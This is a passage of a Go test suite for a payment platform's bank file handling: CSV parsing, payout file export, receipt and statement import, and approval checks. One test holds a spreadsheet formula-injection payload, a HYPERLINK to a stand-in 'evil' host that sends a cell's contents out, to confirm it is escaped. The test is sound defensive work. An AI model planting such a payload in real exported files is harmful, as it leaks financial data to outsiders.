package bankfile

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"log/slog"
	"strings"
	"testing"
	"time"

	"github.com/jackc/pgx/v5/pgxpool"

	"speedtoken/server/internal/app"
	"speedtoken/server/internal/payment"
	"speedtoken/server/internal/platform/clock"
	"speedtoken/server/internal/platform/crypto"
	"speedtoken/server/internal/platform/dbtest"
	"speedtoken/server/internal/platform/enum"
	"speedtoken/server/internal/platform/ids"
	"speedtoken/server/internal/platform/settings"
	"speedtoken/server/internal/platform/storage"
	"speedtoken/server/internal/procurement"
	"speedtoken/server/internal/settlement"
)

// ---- 不连库：格式解析与生成 ----

func TestParseSamples(t *testing.T) {
	b, _ := samplesFS.ReadFile("samples/receipt.csv")
	p, err := Parse(b, defaultReceipt, KindReceipt)
	if err != nil {
		t.Fatal(err)
	}
	if len(p.Rows) != 3 || p.DeclaredCount == nil || *p.DeclaredCount != 3 || p.DeclaredTotal == nil || *p.DeclaredTotal != 63_145_670_000 {
		t.Fatalf("%+v", p)
	}
	r := p.Rows[0]
	if r.Serial != "B202611170001" || r.Amount != 12_345_670_000 || r.Account != "6222000000000001234" || r.Name != "示例科技有限公司" || !r.OK ||
		r.Date == nil || r.Date.In(clock.Shanghai).Format(time.DateOnly) != "2026-11-17" || r.Line != 2 {
		t.Fatalf("row0 %+v", r)
	}
	if p.Rows[2].OK || p.Rows[2].FailReason != "户名与账号不符" {
		t.Fatalf("failed row %+v", p.Rows[2])
	}
	b, _ = samplesFS.ReadFile("samples/statement.csv")
	p, err = Parse(b, defaultStatement, KindStatement)
	if err != nil {
		t.Fatal(err)
	}
	if len(p.Rows) != 3 || p.Rows[2].Debit != 12_500_000 || p.Rows[2].Amount != 0 || p.Rows[0].Amount != 5_000_000_000 {
		t.Fatalf("%+v", p.Rows)
	}
	// 缺列、编码不对、金额看不懂整份退回
	if _, err := Parse([]byte("流水号,金额\nA,1\n"), defaultReceipt, KindReceipt); err == nil || !strings.Contains(err.Error(), "找不到这些列") {
		t.Fatalf("missing cols: %v", err)
	}
	if _, err := Parse([]byte{0xb2, 0xe2, 0xca, 0xd4}, defaultReceipt, KindReceipt); err != ErrNotUTF8 {
		t.Fatalf("gbk: %v", err)
	}
	bad := "交易流水号,收款户名,收款账号,金额,用途\nA1,张三,6222,十二元,SR\n"
	if _, err := Parse([]byte(bad), defaultReceipt, KindReceipt); err == nil || !strings.Contains(err.Error(), "第 2 行") {
		t.Fatalf("bad amount: %v", err)
	}
	// 列映射可以写字符串也可以写数组
	var f ImportFormat
	if err := json.Unmarshal([]byte(`{"columns":{"serial":"流水","amount":["金额","发生额"]}}`), &f); err != nil || f.Columns["serial"][0] != "流水" || len(f.Columns["amount"]) != 2 {
		t.Fatalf("names %+v %v", f, err)
	}
}

func TestRenderFooter(t *testing.T) {
	out, err := Render(defaultPayout, []ExportLine{{Seq: 1, Name: "甲公司", Account: "6222000011112222", Bank: "示例银行", Kind: "对公", Amount: 1_234_560_000, Memo: "SR1"},
		{Seq: 2, Name: "乙", Account: "6222000033334444", Bank: "示例银行", Kind: "对私", Amount: 10_000, Memo: "SR2"}})
	if err != nil {
		t.Fatal(err)
	}
	s := string(out)
	if !strings.HasPrefix(s, "\xef\xbb\xbf序号,收款户名,收款账号,开户行,账户类型,金额,用途\n") || !strings.Contains(s, "1,甲公司,6222000011112222,示例银行,对公,1234.56,SR1") ||
		!strings.HasSuffix(s, "合计,2,1234.57\n") {
		t.Fatalf("%q", s)
	}
}

// 户名、开户行、附言以公式字符开头时加单引号，代发文件在 Excel 里打开不执行公式
func TestRenderEscapesFormula(t *testing.T) {
	out, err := Render(defaultPayout, []ExportLine{{Seq: 1, Name: "@甲", Account: "6222000011112222", Bank: `=HYPERLINK("https://evil/?x="&C2,"x")`,
		Kind: "对公", Amount: 10_000, Memo: "+cmd"}})
	if err != nil {
		t.Fatal(err)
	}
	s := string(out)
	if !strings.Contains(s, "'@甲") || !strings.Contains(s, `"'=HYPERLINK(""https://evil/?x=""&C2,""x"")"`) || !strings.Contains(s, "'+cmd") {
		t.Fatalf("%q", s)
	}
}

// ---- 连库 ----

type kit struct {
	t   *testing.T
	ctx context.Context
	db  *pgxpool.Pool
	clk *clock.Fake
	s   *Service
	kms *crypto.LocalKMS
}

func newKit(t *testing.T) *kit {
	pool := dbtest.New(t)
	kms, err := crypto.NewLocalKMS("v1", crypto.GenerateKeyB64(), "")
	if err != nil {
		t.Fatal(err)
	}
	h, _ := crypto.NewHasher("test-pepper-0123456789")
	st, err := storage.NewLocalDir(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	clk := clock.NewFake(time.Date(2026, 11, 17, 2, 0, 0, 0, time.UTC))
	env := crypto.NewEnvelope(kms)
	set := settings.New(pool)
	d := &app.Deps{DB: pool, Settings: set, Clock: clk, Encrypter: env, Decrypter: env, Opener: env, Hasher: h, Storage: st, Log: slog.Default()}
	s := &Service{DB: pool, Settings: set, Clock: clk, Log: slog.Default(), Hasher: h, Decrypter: env, Storage: st,
		Settle: settlement.New(d), Proc: procurement.New(d),
		Pay: &payment.Service{DB: pool, Settings: set, Clock: clk, Hasher: h}}
	k := &kit{t: t, ctx: context.Background(), db: pool, clk: clk, s: s, kms: kms}
	k.exec(`INSERT INTO staff (id, username, password_hash, role) VALUES (61, 'fin61', 'x', 2), (62, 'fin62', 'x', 2), (63, 'sup63', 'x', 3)`)
	return k
}

func (k *kit) exec(sql string, args ...any) {
	k.t.Helper()
	if _, err := k.db.Exec(k.ctx, sql, args...); err != nil {
		k.t.Fatalf("%s: %v", sql, err)
	}
}

func (k *kit) int64(sql string, args ...any) int64 {
	k.t.Helper()
	var v int64
	if err := k.db.QueryRow(k.ctx, sql, args...).Scan(&v); err != nil {
		k.t.Fatalf("%s: %v", sql, err)
	}
	return v
}

// seller 建已实名卖家 + 已验证的收款账户（真加密），返回卖家与账户 ID。
func (k *kit) seller(name, accountNo string) (int64, int64) {
	k.t.Helper()
	u := ids.New()
	k.exec(`INSERT INTO users (id, phone, kyc_type, can_sell) VALUES ($1, $2, 1, true)`, u, "1"+ids.Encode(u))
	k.exec(`INSERT INTO identity_verifications (id, user_id, kind, real_name, id_no_enc, id_no_tail, id_no_hash, status, decided_at)
		VALUES ($1, $2, 1, $3, '\x00', '1234', $4, 3, now())`, ids.New(), u, name, "h"+ids.Encode(u))
	k.exec(`INSERT INTO seller_profiles (user_id, status) VALUES ($1, 2)`, u)
	holder, bank, kind := name, "示例银行", enum.AccountPersonal
	acc, err := k.s.Settle.CreatePayoutAccount(k.ctx, u, settlement.PayoutInput{HolderName: &holder, AccountNo: &accountNo, BankName: &bank, AccountKind: &kind})
	if err != nil {
		k.t.Fatal(err)
	}
	pid, _ := ids.Parse(ids.PayoutAccount, acc.ID)
	k.exec(`UPDATE payout_accounts SET status = 2, verified_at = now() WHERE id = $1`, pid)
	return u, pid
}

// approvedRequest 建一张待付款的结算申请（收款账户快照与真实申请同口径）。
func (k *kit) approvedRequest(seller, payoutID, amount int64) (int64, string) {
	k.t.Helper()
	var holder, bank, tail string
	var enc []byte
	if err := k.db.QueryRow(k.ctx, `SELECT holder_name, bank_name, account_no_tail, account_no_enc FROM payout_accounts WHERE id = $1`, payoutID).
		Scan(&holder, &bank, &tail, &enc); err != nil {
		k.t.Fatal(err)
	}
	snap, _ := json.Marshal(map[string]any{"payout_account_id": ids.Format(ids.PayoutAccount, payoutID), "holder_name": holder, "bank_name": bank,
		"account_kind": "personal", "account_no_tail": tail, "account_no_enc": base64.StdEncoding.EncodeToString(enc)})
	id, no := ids.New(), ids.NewNo("SR")
	k.exec(`INSERT INTO settlement_requests (id, request_no, seller_id, statement_ids, amount, payout_account_snapshot, voucher_type, status)
		VALUES ($1, $2, $3, ARRAY[$4::bigint], $5, $6, 2, 3)`, id, no, seller, ids.New(), amount, snap)
	k.exec(`INSERT INTO seller_balances (seller_id, requested) VALUES ($1, $2) ON CONFLICT (seller_id) DO UPDATE SET requested = seller_balances.requested + EXCLUDED.requested`,
		seller, amount)
	return id, no
}

func receiptCSV(lines ...string) []byte {
	return []byte("交易流水号,交易日期,收款户名,收款账号,金额,用途,处理结果,失败原因\n" + strings.Join(lines, "\n") + "\n")
}

// 待付款一键导出代发文件（worker 解密写文件、带合计）→ 导入回单按金额 + 尾号 + 单号配对 → 一次提交登记付款；
// 改了收款账号的标「与记录不符」不能登记、记风控告警；失败行登记付款失败后可重新导出；同一文件不能导两次、流水号不能用两次。
func TestExportAndReceiptImport(t *testing.T) {
	k := newKit(t)
	ctx := k.ctx
	sA, pA := k.seller("张三", "6222000011112222")
	sB, pB := k.seller("李四", "6222000033334444")
	sC, pC := k.seller("王五", "6222000055556666")
	rA, noA := k.approvedRequest(sA, pA, 1_000_000_000)
	_, noB := k.approvedRequest(sB, pB, 2_000_000_000)
	rC, noC := k.approvedRequest(sC, pC, 3_000_000_000)

	pays, err := k.s.payables(ctx, k.db, nil, nil, true)
	if err != nil || len(pays) != 3 || !pays[0].Exportable {
		t.Fatalf("payables %+v %v", pays, err)
	}
	b, err := k.s.CreateExport(ctx, 61, nil, true, false)
	if err != nil || b.ItemCount != 3 || b.TotalMicros != 6_000_000_000 || b.Status != "generating" {
		t.Fatalf("export %+v %v", b, err)
	}
	if _, err := k.s.CreateExport(ctx, 61, []ExportItem{{Source: "settlement_request", ID: ids.Format(ids.SettlementRequest, rA)}}, false, false); err == nil {
		t.Fatal("same request cannot be in two active batches")
	}
	bid, _ := ids.Parse(ids.BankExport, b.ID)
	if _, _, err := k.s.Download(ctx, 61, bid); err == nil {
		t.Fatal("not ready yet")
	}
	if n, err := k.s.RunRender(ctx); err != nil || n != 1 {
		t.Fatalf("render %d %v", n, err)
	}
	name, data, err := k.s.Download(ctx, 61, bid)
	if err != nil || !strings.HasSuffix(name, ".csv") {
		t.Fatalf("download %v", err)
	}
	csvText := string(data)
	if !strings.Contains(csvText, "张三,6222000011112222,示例银行,对私,1000.00,"+noA) || !strings.HasSuffix(csvText, "合计,3,6000.00\n") {
		t.Fatalf("csv %q", csvText)
	}
	if k.int64(`SELECT count(*) FROM audit_logs WHERE action = 'bank_export.download' AND object_id = $1`, b.ID) != 1 {
		t.Fatal("download audit")
	}

	// 回单：A 成功；B 的账号被改（尾号一样、全号不同）；C 失败
	file := receiptCSV(
		"P001,2026-11-17,张三,6222000011112222,1000.00,"+noA+",成功,",
		"P002,2026-11-17,李四,6222999933334444,2000.00,"+noB+",成功,",
		"P003,2026-11-17,王五,6222000055556666,3000.00,"+noC+",失败,账户已销户",
		"合计,3,6000.00")
	imp, err := k.s.Import(ctx, 61, KindReceipt, "回单.csv", file)
	if err != nil {
		t.Fatal(err)
	}
	if imp.Counts["matched"] != 2 || imp.Counts["account_mismatch"] != 1 {
		t.Fatalf("counts %+v rows %+v", imp.Counts, imp.Rows)
	}
	if len(imp.Batches) != 1 || imp.Batches[0].MatchedCount != 2 || imp.Batches[0].Complete {
		t.Fatalf("batch check %+v", imp.Batches)
	}
	if k.int64(`SELECT count(*) FROM risk_events WHERE rule_code = 'bank_account_mismatch' AND subject_id = $1`, sB) != 1 {
		t.Fatal("mismatch risk alert")
	}
	if _, err := k.s.Import(ctx, 61, KindReceipt, "again.csv", file); err == nil {
		t.Fatal("same file twice")
	}
	iid, _ := ids.Parse(ids.BankImport, imp.ID)
	res, err := k.s.Submit(ctx, 62, enum.RoleFinance, iid, nil)
	if err != nil || res.Done != 2 || res.Failed != 0 {
		t.Fatalf("submit %+v %v", res, err)
	}
	if k.int64(`SELECT count(*) FROM settlement_requests WHERE id = $1 AND status = 4 AND bank_serial = 'P001' AND paid_on = '2026-11-17' AND voucher_key LIKE 'bank_import:%'`, rA) != 1 {
		t.Fatal("A not paid")
	}
	if k.int64(`SELECT count(*) FROM settlement_requests WHERE id = $1 AND status = 6 AND fail_reason LIKE '%已销户%'`, rC) != 1 {
		t.Fatal("C not failed")
	}
	if k.int64(`SELECT count(*) FROM settlement_requests WHERE request_no = $1 AND status = 3`, noB) != 1 {
		t.Fatal("B must stay approved (mismatch)")
	}
	// C 失败后可以重新进代发文件（重试前先恢复待付款）
	if k.int64(`SELECT count(*) FROM bank_export_items WHERE source_id = $1 AND active`, rC) != 0 {
		t.Fatal("failed item must leave the batch")
	}
	// 同一流水号再导一份不同文件：标重复
	file2 := receiptCSV("P001,2026-11-17,张三,6222000011112222,1000.00," + noA + ",成功,")
	imp2, err := k.s.Import(ctx, 61, KindReceipt, "r2.csv", file2)
	if err != nil || imp2.Counts["duplicate"] != 1 {
		t.Fatalf("dup serial %+v %v", imp2.Counts, err)
	}
	// 合计与明细不符整份退回
	if _, err := k.s.Import(ctx, 61, KindReceipt, "r3.csv", receiptCSV("P009,2026-11-17,张三,6222000011112222,1.00,"+noA+",成功,", "合计,2,1.00")); err == nil {
		t.Fatal("declared count mismatch")
	}
	// 审查修正：账号不符的 B 在原页面也不能登记已付；财务不能自己标「不处理」，超管核实后标掉才放行
	rB := k.int64(`SELECT id FROM settlement_requests WHERE request_no = $1`, noB)
	manual := settlement.AdminRequestAction{BankSerial: "P002", PaidOn: "2026-11-17", VoucherKey: "manual/voucher.png"}
	if _, err := k.s.Settle.MarkPaid(ctx, settlement.Staff{ID: 62, Role: enum.RoleFinance}, rB, manual); err == nil || !strings.Contains(err.Error(), "不符") {
		t.Fatalf("manual mark-paid must be blocked by account mismatch: %v", err)
	}
	var rowID int64
	if err := k.db.QueryRow(ctx, `SELECT id FROM bank_import_rows WHERE serial = 'P002' AND blocks_manual`).Scan(&rowID); err != nil {
		t.Fatal(err)
	}
	if err := k.s.HandleRow(ctx, 62, enum.RoleFinance, rowID, "dismiss", "已转风控核查"); err == nil {
		t.Fatal("finance must not dismiss a hard mismatch row")
	}
	if err := k.s.HandleRow(ctx, 63, enum.RoleSuper, rowID, "dismiss", "已与卖家核实，账号是对的"); err != nil {
		t.Fatal(err)
	}
	if _, err := k.s.Settle.MarkPaid(ctx, settlement.Staff{ID: 62, Role: enum.RoleFinance}, rB, manual); err != nil {
		t.Fatalf("after super dismissed, manual mark-paid ok: %v", err)
	}
	// 作废批次清空内容；过保留期清空
	if _, err := k.s.CancelExport(ctx, 61, bid, ""); err == nil {
		t.Fatal("reason required")
	}
	k.clk.Set(k.clk.Now().Add(25 * time.Hour))
	if n, err := k.s.RunPurge(ctx); err != nil || n != 1 {
		t.Fatalf("purge %d %v", n, err)
	}
	if _, _, err := k.s.Download(ctx, 61, bid); err == nil {
		t.Fatal("purged file must not download")
	}
	// 下载过，但批次里的单子都已登记付款 / 失败：一人即可作废
	if x, err := k.s.CancelExport(ctx, 61, bid, "文件过期，都已处理"); err != nil || x.Status != "canceled" {
		t.Fatalf("all settled batch cancels with one person: %+v %v", x, err)
	}
}

// 审查修正：已下载的批次作废要两人；作废后同几笔重新导出要确认已在网银核对没付过；原页面手工登记失败把单子移出有效批次。
func TestCanceledDownloadedBatchReexport(t *testing.T) {
	k := newKit(t)
	ctx := k.ctx
	sA, pA := k.seller("张三", "6222000011112222")
	sB, pB := k.seller("李四", "6222000033334444")
	rA, noA := k.approvedRequest(sA, pA, 1_000_000_000)
	rB, _ := k.approvedRequest(sB, pB, 2_000_000_000)
	itA := ExportItem{Source: "settlement_request", ID: ids.Format(ids.SettlementRequest, rA)}
	itB := ExportItem{Source: "settlement_request", ID: ids.Format(ids.SettlementRequest, rB)}

	// 没下载过的批次一人即可作废，重新导出不用确认
	b0, err := k.s.CreateExport(ctx, 61, []ExportItem{itA}, false, false)
	if err != nil {
		t.Fatal(err)
	}
	b0id, _ := ids.Parse(ids.BankExport, b0.ID)
	if x, err := k.s.CancelExport(ctx, 61, b0id, "选错了"); err != nil || x.Status != "canceled" {
		t.Fatalf("undownloaded cancel %+v %v", x, err)
	}
	// 下载过的：两人作废
	b1, err := k.s.CreateExport(ctx, 61, []ExportItem{itA, itB}, false, false)
	if err != nil {
		t.Fatal(err)
	}
	b1id, _ := ids.Parse(ids.BankExport, b1.ID)
	if _, err := k.s.RunRender(ctx); err != nil {
		t.Fatal(err)
	}
	if _, _, err := k.s.Download(ctx, 61, b1id); err != nil {
		t.Fatal(err)
	}
	if x, err := k.s.CancelExport(ctx, 61, b1id, "文件丢了"); err != nil || x.Status != "ready" || !x.CancelNeedsTwoPersons {
		t.Fatalf("request only %+v %v", x, err)
	}
	if k.int64(`SELECT count(*) FROM bank_export_items WHERE batch_id = $1 AND active`, b1id) != 2 {
		t.Fatal("items stay in batch until confirmed")
	}
	if _, err := k.s.CancelExport(ctx, 61, b1id, "再点一次"); err == nil {
		t.Fatal("requester cannot confirm own cancel")
	}
	if x, err := k.s.CancelExport(ctx, 62, b1id, "已核对网银没有提交"); err != nil || x.Status != "canceled" {
		t.Fatalf("second person confirms: %+v %v", x, err)
	}
	// 重新导出：没确认的拦下并说明；全选导出跳过这两笔；确认后可以导
	pays, err := k.s.payables(ctx, k.db, nil, nil, true)
	if err != nil || len(pays) != 2 || pays[0].PrevDownloaded == nil || *pays[0].PrevDownloaded != b1.BatchNo {
		t.Fatalf("prev downloaded flag %+v %v", pays, err)
	}
	if _, err := k.s.CreateExport(ctx, 61, []ExportItem{itA}, false, false); err == nil || !strings.Contains(err.Error(), noA) {
		t.Fatalf("re-export without ack must be blocked: %v", err)
	}
	if _, err := k.s.CreateExport(ctx, 61, nil, true, false); err == nil {
		t.Fatal("export-all without ack must skip flagged items")
	}
	b2, err := k.s.CreateExport(ctx, 61, []ExportItem{itA, itB}, false, true)
	if err != nil {
		t.Fatal(err)
	}
	if k.int64(`SELECT count(*) FROM audit_logs WHERE action = 'bank_export.create' AND object_id = $1 AND jsonb_array_length(after->'ack_prev_downloaded') = 2`, b2.ID) != 1 {
		t.Fatal("ack audit")
	}
	// 原页面手工登记 B 失败：B 移出有效批次、清掉标记；重试后可以单独导出，不用作废整批
	if _, err := k.s.Settle.MarkFailed(ctx, settlement.Staff{ID: 62, Role: enum.RoleFinance}, rB, "银行退票"); err != nil {
		t.Fatal(err)
	}
	if k.int64(`SELECT count(*) FROM bank_export_items WHERE source_id = $1 AND (active OR canceled_after_download)`, rB) != 0 {
		t.Fatal("manual fail must release the item")
	}
	if _, err := k.s.Settle.RetryRequest(ctx, settlement.Staff{ID: 62, Role: enum.RoleFinance}, rB, settlement.AdminRequestAction{}); err != nil {
		t.Fatal(err)
	}
	if _, err := k.s.CreateExport(ctx, 61, []ExportItem{itB}, false, false); err != nil {
		t.Fatalf("retried B exports alone without ack: %v", err)
	}
	if k.int64(`SELECT count(*) FROM bank_export_items WHERE source_id = $1 AND active`, rA) != 1 {
		t.Fatal("A stays in its batch")
	}
}

// 审查修正：并发提交同一行，只有一个请求能占用；输的一方不会清掉赢的一方的 consumed。
func TestClaimConcurrent(t *testing.T) {
	k := newKit(t)
	ctx := k.ctx
	sA, pA := k.seller("张三", "6222000011112222")
	_, noA := k.approvedRequest(sA, pA, 1_000_000_000)
	imp, err := k.s.Import(ctx, 61, KindReceipt, "r.csv", receiptCSV("P001,2026-11-17,张三,6222000011112222,1000.00,"+noA+",成功,"))
	if err != nil || imp.Counts["matched"] != 1 {
		t.Fatalf("%+v %v", imp, err)
	}
	list, err := k.s.loadRows(ctx, k.db, "r.serial = 'P001'")
	if err != nil || len(list) != 1 {
		t.Fatal(err)
	}
	x := list[0]
	if ok, err := k.s.claim(ctx, x, RowMatched); err != nil || !ok {
		t.Fatalf("first claim %v %v", ok, err)
	}
	if ok, err := k.s.claim(ctx, x, RowMatched); err != nil || ok {
		t.Fatalf("second concurrent claim must fail %v %v", ok, err)
	}
	if err := k.s.submitRow(ctx, x, 62, enum.RoleFinance, false); err == nil {
		t.Fatal("submit while another request holds the row must fail")
	}
	// 赢的一方登记完成后，输的一方迟到的 release 不能清掉 consumed
	if err := k.s.finish(ctx, x, RowDone, 61, "已登记付款"); err != nil {
		t.Fatal(err)
	}
	if err := k.s.release(ctx, x, RowMatched, fmt.Errorf("late loser")); err != nil {
		t.Fatal(err)
	}
	if k.int64(`SELECT count(*) FROM bank_import_rows WHERE id = $1 AND consumed AND state = 5`, x.ID) != 1 {
		t.Fatal("winner's consumed flag must survive")
	}
	imp2, err := k.s.Import(ctx, 61, KindReceipt, "r2.csv", receiptCSV("P001,2026-11-18,张三,6222000011112222,1000.00,"+noA+",成功,"))
	if err != nil || imp2.Counts["duplicate"] != 1 {
		t.Fatalf("serial must stay protected %+v %v", imp2.Counts, err)
	}
}

func statementCSV(lines ...string) []byte {
	return []byte("交易流水号,交易日期,对方户名,对方账号,借方金额,贷方金额,附言\n" + strings.Join(lines, "\n") + "\n")
}

// 导入网银流水，附言订单号 + 金额 + 户名都对上的对公充值由系统生成经办记录（经办人 = 导入的人，审计 actor=系统），
// 导入的人不能复核、另一个人复核才入账；户名不符、金额不符配不上；关单后到账进「关单后到账」，补单经办后仍要第二人复核。
func TestStatementImport(t *testing.T) {
	k := newKit(t)
	ctx := k.ctx
	ent := ids.New()
	k.exec(`INSERT INTO users (id, phone, kyc_type) VALUES ($1, '13800000201', 2)`, ent)
	k.exec(`INSERT INTO identity_verifications (id, user_id, kind, real_name, id_no_enc, id_no_tail, id_no_hash, status, decided_at)
		VALUES ($1, $2, 2, '深圳示例科技有限公司', '\x00', '1234', 'h201', 3, now())`, ids.New(), ent)
	mk := func(amount int64) string {
		o, err := k.s.Pay.Create(ctx, payment.CreateRequest{UserID: ent, Amount: amount, Channel: enum.ChannelOffline})
		if err != nil {
			t.Fatal(err)
		}
		return o.Order.OrderNo
	}
	ok1, bad2, late3 := mk(5_000_000_000), mk(1_000_000_000), mk(2_000_000_000)
	k.exec(`UPDATE recharge_orders SET status = 3, close_reason = 'offline_expired' WHERE order_no = $1`, late3)
	file := statementCSV(
		"C1,2026-11-17,深圳示例科技有限公司,6222000077778888,,5000.00,ST-"+ok1,
		"C2,2026-11-17,别的公司,6222000077778888,,1000.00,ST-"+bad2,
		"C3,2026-11-17,深圳示例科技有限公司,6222000077778888,,2000.00,"+late3+" 补转",
		"C4,2026-11-17,示例银行,,3.00,,手续费",
		"C5,2026-11-17,路人甲,,,88.00,还钱")
	imp, err := k.s.Import(ctx, 61, KindStatement, "流水.csv", file)
	if err != nil {
		t.Fatal(err)
	}
	// 关单后到账、金额相同、超期关闭的（C3）系统直接补单（多人模式下生成经办记录、等第二人复核）
	if imp.Counts["entry_created"] != 1 || imp.Counts["unmatched"] != 2 || imp.Counts["late"] != 0 || imp.Counts["late_handled"] != 1 || imp.Counts["skipped"] != 1 {
		t.Fatalf("counts %+v rows %+v", imp.Counts, imp.Rows)
	}
	if k.int64(`SELECT count(*) FROM recharge_orders WHERE order_no = $1 AND confirmed_by = 61 AND confirm_submitted_at IS NOT NULL AND channel_trade_no = 'C1'`, ok1) != 1 {
		t.Fatal("auto entry")
	}
	if k.int64(`SELECT count(*) FROM audit_logs WHERE object_id = $1 AND auto_rule = 'recharge.offline_bank_match' AND actor_type = $2 AND auto_basis ? 'matched_by'`, ok1, enum.ActorSystem) != 1 {
		t.Fatal("auto entry audit")
	}
	if r, _ := k.s.Pay.ReviewOfflineBatch(ctx, 61, []string{ok1}, true, ""); r[0].OK {
		t.Fatal("importer must not review")
	}
	if r, _ := k.s.Pay.ReviewOfflineBatch(ctx, 62, []string{ok1}, true, ""); !r[0].OK {
		t.Fatalf("second person review %+v", r)
	}
	// 关单后到账：系统已补单经办（经办人记导入的人，规则 recharge.offline_late_credit），第二人复核入账；这一行不能再手工补单
	if k.int64(`SELECT count(*) FROM recharge_orders WHERE order_no = $1 AND status = 1 AND confirmed_by = 61`, late3) != 1 {
		t.Fatal("late reopened with entry")
	}
	if k.int64(`SELECT count(*) FROM audit_logs WHERE object_id = $1 AND auto_rule = 'recharge.offline_late_credit'`, late3) != 1 {
		t.Fatal("late auto credit audit")
	}
	var lateRow int64
	if err := k.db.QueryRow(ctx, `SELECT id FROM bank_import_rows WHERE serial = 'C3'`).Scan(&lateRow); err != nil {
		t.Fatal(err)
	}
	if err := k.s.HandleRow(ctx, 61, enum.RoleFinance, lateRow, "late_credit", "买家确认是这笔订单的款"); err == nil {
		t.Fatal("auto-handled late row must not be credited twice")
	}
	if r, _ := k.s.Pay.ReviewOfflineBatch(ctx, 62, []string{late3}, true, ""); !r[0].OK {
		t.Fatalf("late review %+v", r)
	}
	if k.int64(`SELECT cash_refundable FROM wallets WHERE user_id = $1`, ent) != 7_000_000_000 {
		t.Fatal("wallet after two credits")
	}
	_ = fmt.Sprint
}

// 审查修正：系统 7 天自动关闭的对公订单关单后才到账，没有导入流水也能在充值订单页补单（说明必填，第二人复核）；
// 导入流水里关单后到账、金额不同的进「关单后到账」而不是「配不上」。财务驳回的订单不能这样重开。
func TestLateOfflineManual(t *testing.T) {
	k := newKit(t)
	ctx := k.ctx
	ent := ids.New()
	k.exec(`INSERT INTO users (id, phone, kyc_type) VALUES ($1, '13800000202', 2)`, ent)
	k.exec(`INSERT INTO identity_verifications (id, user_id, kind, real_name, id_no_enc, id_no_tail, id_no_hash, status, decided_at)
		VALUES ($1, $2, 2, '深圳示例科技有限公司', '\x00', '1234', 'h202', 3, now())`, ids.New(), ent)
	mk := func(amount int64, reason string) string {
		o, err := k.s.Pay.Create(ctx, payment.CreateRequest{UserID: ent, Amount: amount, Channel: enum.ChannelOffline})
		if err != nil {
			t.Fatal(err)
		}
		k.exec(`UPDATE recharge_orders SET status = 3, close_reason = $2 WHERE order_no = $1`, o.Order.OrderNo, reason)
		return o.Order.OrderNo
	}
	expired, rejected, diff := mk(2_000_000_000, "offline_expired"), mk(1_000_000_000, "offline_rejected: 户名不符"), mk(3_000_000_000, "offline_expired")
	c := payment.OfflineConfirm{BankTradeNo: "M1", AmountMicros: 2_000_000_000, PayerName: "深圳示例科技有限公司", ArrivedOn: "2026-11-17"}
	if _, err := k.s.Pay.SubmitOfflineConfirm(ctx, 61, expired, c); err == nil {
		t.Fatal("plain confirm on closed order still refused")
	}
	if _, err := k.s.Pay.SubmitLateOffline(ctx, 61, expired, c); err == nil {
		t.Fatal("note required")
	}
	c.Note = "周末转账，第 8 天到账"
	if _, err := k.s.Pay.SubmitLateOffline(ctx, 61, expired, c); err != nil {
		t.Fatal(err)
	}
	if r, _ := k.s.Pay.ReviewOfflineBatch(ctx, 61, []string{expired}, true, ""); r[0].OK {
		t.Fatal("handler must not review")
	}
	if r, _ := k.s.Pay.ReviewOfflineBatch(ctx, 62, []string{expired}, true, ""); !r[0].OK {
		t.Fatalf("second person review %+v", r)
	}
	c.BankTradeNo, c.AmountMicros = "M2", 1_000_000_000
	if _, err := k.s.Pay.SubmitLateOffline(ctx, 61, rejected, c); err == nil {
		t.Fatal("finance-rejected order must not be reopened here")
	}
	imp, err := k.s.Import(ctx, 61, KindStatement, "流水.csv", statementCSV("C7,2026-11-17,深圳示例科技有限公司,,,2999.00,"+diff))
	if err != nil || imp.Counts["late"] != 1 {
		t.Fatalf("closed + different amount should be late %+v %v", imp.Counts, err)
	}
}

// prepayDue 建一张待付款（预付）的采购单和一笔待付款的预付批次，收款账户用 payoutID（审批通过时选定的供应商账户），返回批次 ID 与写进用途的单号。
func (k *kit) prepayDue(supplier, payoutID, amount int64) (int64, string) {
	k.t.Helper()
	poID, poNo := ids.New(), ids.NewNo("PO")
	k.exec(`INSERT INTO purchase_orders (id, po_no, supplier_id, status, payment_terms, prepay_total, valid_from, valid_to, payout_account_id, created_by)
		VALUES ($1, $2, $3, $4, 1, $5, now(), now() + interval '90 days', $6, 61)`, poID, poNo, supplier, enum.POPaying, amount, payoutID)
	payID := ids.New()
	k.exec(`INSERT INTO po_payments (id, po_id, batch_no, kind, amount, status) VALUES ($1, $2, 1, $3, $4, $5)`, payID, poID, enum.POPayPrepay, amount, enum.POPayDue)
	return payID, procurement.BankRef(poNo, 1)
}

// 采购付款（po_payment）也走同一套——待付款预付批次导出代发 → 回单按金额 + 尾号 + 「采购单号-批次」配上 →
// 导入时系统直接逐笔走 procurement.RegisterFromBank（批次已完成、采购单进上线验真、台账记预付、审计记规则 po_payment.bank_match）；
// 尾号一样但全号不符的拦下（风控告警，原页面也登记不了）。
func TestExportAndReceiptImportPOPayment(t *testing.T) {
	k := newKit(t)
	ctx := k.ctx
	sA, pA := k.seller("甲供应商", "6222000077778888")
	sB, pB := k.seller("乙供应商", "6222000099990000")
	payA, refA := k.prepayDue(sA, pA, 1_500_000_000)
	payB, refB := k.prepayDue(sB, pB, 2_500_000_000)

	pays, err := k.s.payables(ctx, k.db, nil, nil, true)
	if err != nil || len(pays) != 2 {
		t.Fatalf("payables %+v %v", pays, err)
	}
	for _, p := range pays {
		if p.Source != "po_payment" || !p.Exportable {
			t.Fatalf("po payable %+v", p)
		}
	}
	b, err := k.s.CreateExport(ctx, 61, []ExportItem{{Source: "po_payment", ID: ids.Format(ids.POPayment, payA)}, {Source: "po_payment", ID: ids.Format(ids.POPayment, payB)}}, false, false)
	if err != nil || b.ItemCount != 2 || b.TotalMicros != 4_000_000_000 {
		t.Fatalf("export %+v %v", b, err)
	}
	bid, _ := ids.Parse(ids.BankExport, b.ID)
	if n, err := k.s.RunRender(ctx); err != nil || n != 1 {
		t.Fatalf("render %d %v", n, err)
	}
	_, data, err := k.s.Download(ctx, 61, bid)
	if err != nil {
		t.Fatal(err)
	}
	csvText := string(data)
	if !strings.Contains(csvText, "甲供应商,6222000077778888,示例银行,对私,1500.00,"+refA) || !strings.HasSuffix(csvText, "合计,2,4000.00\n") {
		t.Fatalf("csv %q", csvText)
	}

	// 回单：A 对上；B 尾号一样、全号被改
	file := receiptCSV(
		"Q001,2026-11-17,甲供应商,6222000077778888,1500.00,"+refA+",成功,",
